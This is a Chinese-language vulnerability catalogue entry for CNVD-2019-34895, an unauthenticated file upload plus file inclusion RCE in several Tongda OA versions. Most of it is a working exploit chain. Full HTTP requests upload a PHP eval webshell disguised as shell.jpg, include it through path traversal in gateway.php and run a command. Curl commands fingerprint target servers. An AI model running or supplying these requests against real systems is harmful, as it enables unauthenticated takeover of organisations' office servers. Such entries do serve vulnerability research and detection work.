---
title: 通达OA 前台文件上传+文件包含 RCE
severity: critical
product: tongda-oa
versions: V11.1-V11.3, 2017, 2016, 2015, 2013
ports: 80
keywords: CNVD-2019-34895, rce, file_upload, file_inclusion, file_include, 无需认证, 国产, oa, 通达OA, Office Anywhere, MYOA, /ispirit/, /general/, tongda-oa
entry: 上传文件后通过文件包含访问，确认命令执行结果。
verified: false
sources: WgpSec AboutSecurity · Vuln/web/tongda-oa/CNVD-2019-34895.md
---

## 指纹

- 通达OA
- Office Anywhere
- MYOA
- /ispirit/
- /general/

## 漏洞描述

通达OA 多个版本存在前台未授权文件上传漏洞，攻击者可以上传恶意文件，然后利用文件包含漏洞执行上传的文件，实现远程代码执行。

## 影响版本

- V11.3, V11.2, V11.1
- 2017, 2016, 2015, 2013

## 前置条件

- 无需认证
- 通达OA默认安装配置

## 利用步骤

### Step 1: 未授权文件上传

```http
POST /ispirit/im/upload.php HTTP/1.1
Host: target.com
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary

------WebKitFormBoundary
Content-Disposition: form-data; name="UPLOAD_MODE"

2
------WebKitFormBoundary
Content-Disposition: form-data; name="P"

123
------WebKitFormBoundary
Content-Disposition: form-data; name="DEST_UID"

1
------WebKitFormBoundary
Content-Disposition: form-data; name="ATTACHMENT"; filename="shell.jpg"
Content-Type: image/jpeg

<?php @eval($_POST['cmd']);?>
------WebKitFormBoundary--
```

响应返回上传路径: `{"status":1,"content":"im/2026/shell.jpg"}`

### Step 2: 文件包含执行

```http
POST /ispirit/interface/gateway.php HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded

json={"url":"/general/../../attach/im/2026/shell.jpg"}
```

### Step 3: 执行命令

```http
POST /ispirit/interface/gateway.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

json={"url":"/general/../../attach/im/2026/shell.jpg"}&cmd=whoami
```

## Payload

```php
# 上传的webshell内容
<?php @eval($_POST['cmd']);?>
```

## 指纹确认

```bash
# 通达OA 特征
curl -s http://target/ | grep -i "office anywhere\|通达\|MYOA"
curl -s http://target/inc/expired.php  # 版本信息
```

## 验证方法

上传文件后通过文件包含访问，确认命令执行结果。

## 参考

- 上游条目：WgpSec AboutSecurity `Vuln/web/tongda-oa/CNVD-2019-34895.md`
